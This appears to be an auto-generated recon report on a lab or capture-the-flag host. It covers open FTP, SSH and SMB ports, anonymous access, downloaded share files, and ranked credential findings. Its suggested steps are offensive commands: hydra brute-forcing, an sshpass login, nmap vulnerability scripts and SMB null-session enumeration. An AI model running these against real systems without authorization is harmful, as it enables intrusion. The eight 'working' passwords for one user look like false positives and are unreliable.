# recon report — 10.49.186.23
_generated 2026-12-09 18:14_

## Open ports
| port | type | service |
|---|---|---|
| 21 | tcp | 220 NamelessOne's FTP Server! |
| 22 | tcp | SSH-2.0-OpenSSH_7.6p1 Ubuntu-4ubuntu0.3 |
| 139 | tcp | (no banner) |
| 445 | tcp | (no banner) |

## Confirmed web vulnerabilities
_none_

## Loot
- `ftp`: anonymous login OK
- `smb`: shares: ['print$', 'pics']
- `smb:pics/puppos.jpeg`: (binary file downloaded — open manually)
- `smb:pics/corgo2.jpg`: (binary file downloaded — open manually)

## Ranked findings
| score | type | detail |
|---|---|---|
| 100 | cred-works | SMB login works: information:Password |
| 100 | cred-works | SMB login works: namelessone:123456 |
| 100 | cred-works | SMB login works: information:password |
| 100 | cred-works | SMB login works: information:admin |
| 100 | cred-works | SMB login works: information:root |
| 100 | cred-works | SMB login works: information:toor |
| 100 | cred-works | SMB login works: information:123456 |
| 100 | cred-works | SMB login works: information:letmein |
| 80 | cred-works | try SSH: sshpass -p '123456' ssh information@10.49.186.23 |
| 70 | anon-ftp | anonymous FTP allowed |
| 65 | smb-share | SMB shares: ['print$', 'pics'] |
| 55 | smb-users | users found: ['information', 'namelessone'] |

## Suggested next steps

### [21] 220 NamelessOne's FTP Server!
- `ftp 10.49.186.23   # anonymous / anonymous`  — anonymous access
- `nmap -p21 --script ftp-anon,ftp-vsftpd-backdoor,ftp-proftpd-backdoor -sV 10.49.186.23`  — FTP vulns
- `hydra -L users.txt -P rockyou.txt ftp://10.49.186.23`  — brute if anon fails

### [22] SSH-2.0-OpenSSH_7.6p1 Ubuntu-4ubuntu0.3
- `ssh user@10.49.186.23   # try found/known creds`  — weak creds
- `nmap -p22 --script ssh-auth-methods,ssh2-enum-algos 10.49.186.23`  — auth methods
- `use CVE-2018-15473 script if OpenSSH <7.7`  — valid usernames
- `hydra -l <user> -P rockyou.txt ssh://10.49.186.23   # last resort`  — brute (known user)

### [139] 
- `enum4linux -a 10.49.186.23`  — SMB/NetBIOS enum
- `smbclient -N -L //10.49.186.23`  — list shares (null)
- `nmblookup -A 10.49.186.23`  — NetBIOS names

### [445] 
- `enum4linux-ng -A 10.49.186.23`  — full SMB enum
- `smbmap -H 10.49.186.23   # (and -u anonymous)`  — share permissions
- `smbclient -N //10.49.186.23/<share>`  — browse share (null)
- `nmap -p445 --script smb-vuln-* 10.49.186.23`  — MS17-010/SambaCry etc.
